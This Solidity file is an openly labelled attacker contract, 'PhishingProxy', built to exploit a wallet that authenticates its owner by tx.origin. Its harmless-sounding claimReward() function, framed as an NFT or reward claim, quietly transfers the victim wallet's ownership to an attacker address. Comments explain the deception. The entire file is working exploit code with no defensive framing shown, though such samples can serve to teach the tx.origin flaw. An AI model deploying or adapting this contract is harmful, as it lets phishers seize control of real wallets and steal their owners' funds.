// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IAdminWallet {
    function transferOwnership(address newOwner) external;
    function emergencyWithdraw(address payable recipient) external;
}

/**
 * @title PhishingProxy (Attacker Contract for tx.origin Exploitation)
 * @notice Tricks AdminWallet owner into interacting with this contract,
 * which secretly hijacks wallet ownership in the background.
 */
contract PhishingProxy {
    IAdminWallet public targetWallet;
    address public attacker;

    event TrapTriggered(address indexed victimOrigin, address indexed newOwner);

    constructor(address _targetWallet, address _attacker) {
        targetWallet = IAdminWallet(_targetWallet);
        attacker = _attacker;
    }

    // Victim calls this innocent-looking function (e.g. claim NFT / claim reward)
    function claimReward() external payable {
        // Because victim initiated transaction, tx.origin == victim (the wallet owner!)
        targetWallet.transferOwnership(attacker);
        emit TrapTriggered(tx.origin, attacker);
    }
}
